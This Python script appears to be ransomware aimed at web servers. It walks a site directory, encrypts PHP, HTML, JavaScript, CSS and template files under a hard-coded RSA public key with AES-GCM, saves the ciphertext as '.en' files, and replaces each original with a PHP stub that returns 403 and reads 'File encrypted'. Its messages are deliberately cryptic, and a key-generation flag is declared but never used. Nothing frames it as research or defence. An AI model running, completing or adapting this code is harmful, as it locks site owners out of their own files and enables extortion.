#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import argparse
import os
import stat
import struct
import sys
from pathlib import Path

try:
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import padding, rsa
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
except ImportError:
    sys.exit("UNK1")

BASE_DIR = Path("/mydata")

PUBLIC_KEY_PEM = """-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA...
-----END PUBLIC KEY-----
"""

EXTENSIONS = {
    ".php", ".phtml", ".inc",
    ".html", ".htm", ".xhtml", ".shtml",
    ".js", ".mjs", ".css",
    ".jsx", ".tsx", ".vue",
    ".tpl", ".twig",
}

PLACEHOLDER_TEXT = "<?php http_response_code(403); exit('File encrypted'); ?>\n"

ENCRYPTED_SUFFIX = ".en"
MAGIC = b"ENCFILE1"
SKIP_DIRS = {"node_modules", ".git", ".svn", "vendor", "__pycache__"}


def load_constant_public_key(pem_str: str):
    cleaned = pem_str.strip()
    if not cleaned or "MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA..." in cleaned:
        sys.exit("GG")
    return serialization.load_pem_public_key(cleaned.encode("utf-8"))


def encrypt_bytes(public_key, data: bytes) -> bytes:
    aes_key = os.urandom(32)
    nonce = os.urandom(12)
    ciphertext = AESGCM(aes_key).encrypt(nonce, data, MAGIC)
    wrapped = public_key.encrypt(
        aes_key,
        padding.OAEP(
            mgf=padding.MGF1(algorithm=hashes.SHA256()),
            algorithm=hashes.SHA256(),
            label=None,
        ),
    )
    return MAGIC + struct.pack(">I", len(wrapped)) + wrapped + nonce + ciphertext


def iter_target_files(base: Path):
    for root, dirs, files in os.walk(base):
        dirs[:] = [d for d in dirs if d not in SKIP_DIRS]
        for name in files:
            if name.endswith(ENCRYPTED_SUFFIX) or name.endswith(".tmp"):
                continue
            p = Path(root) / name
            if p.is_symlink() or not p.is_file():
                continue
            if p.suffix.lower() in EXTENSIONS:
                yield p


def main() -> None:
    parser = argparse.ArgumentParser(description="2")
    parser.add_argument("--base-dir", default=str(BASE_DIR), help="2")
    parser.add_argument("--gen-keys", action="store_true", help="4")
    parser.add_argument("--dry-run", action="store_true", help="5")
    args = parser.parse_args()

    base = Path(args.base_dir).resolve()
    if not base.is_dir():
        sys.exit(f"?21{base}")

    public_key = load_constant_public_key(PUBLIC_KEY_PEM)

    done = skipped = failed = 0
    for path in iter_target_files(base):
        out = path.with_name(path.name + ENCRYPTED_SUFFIX)
        try:
            if out.exists():
                print(f"p {out}")
                skipped += 1
                continue

            data = path.read_bytes()
            if data.decode("utf-8", errors="ignore").strip() == PLACEHOLDER_TEXT.strip():
                print(f"[jl] {path}")
                skipped += 1
                continue

            blob = encrypt_bytes(public_key, data)

            if args.dry_run:
                print(f"[lk] {path} -> {out} ({len(data)} bytes)")
                done += 1
                continue

            tmp = out.with_name(out.name + ".tmp")
            tmp.write_bytes(blob)
            os.chmod(tmp, stat.S_IMODE(path.stat().st_mode))
            tmp.replace(out)

            with open(path, "w", encoding="utf-8") as f:
                f.write(PLACEHOLDER_TEXT)

            print(f"[9o] {path} -> {out}")
            done += 1

        except Exception as e:
            print(f"[kl] {path}: {e}")
            failed += 1

    print(f"F {done} F {skipped}  {failed} ")


if __name__ == "__main__":
    main()
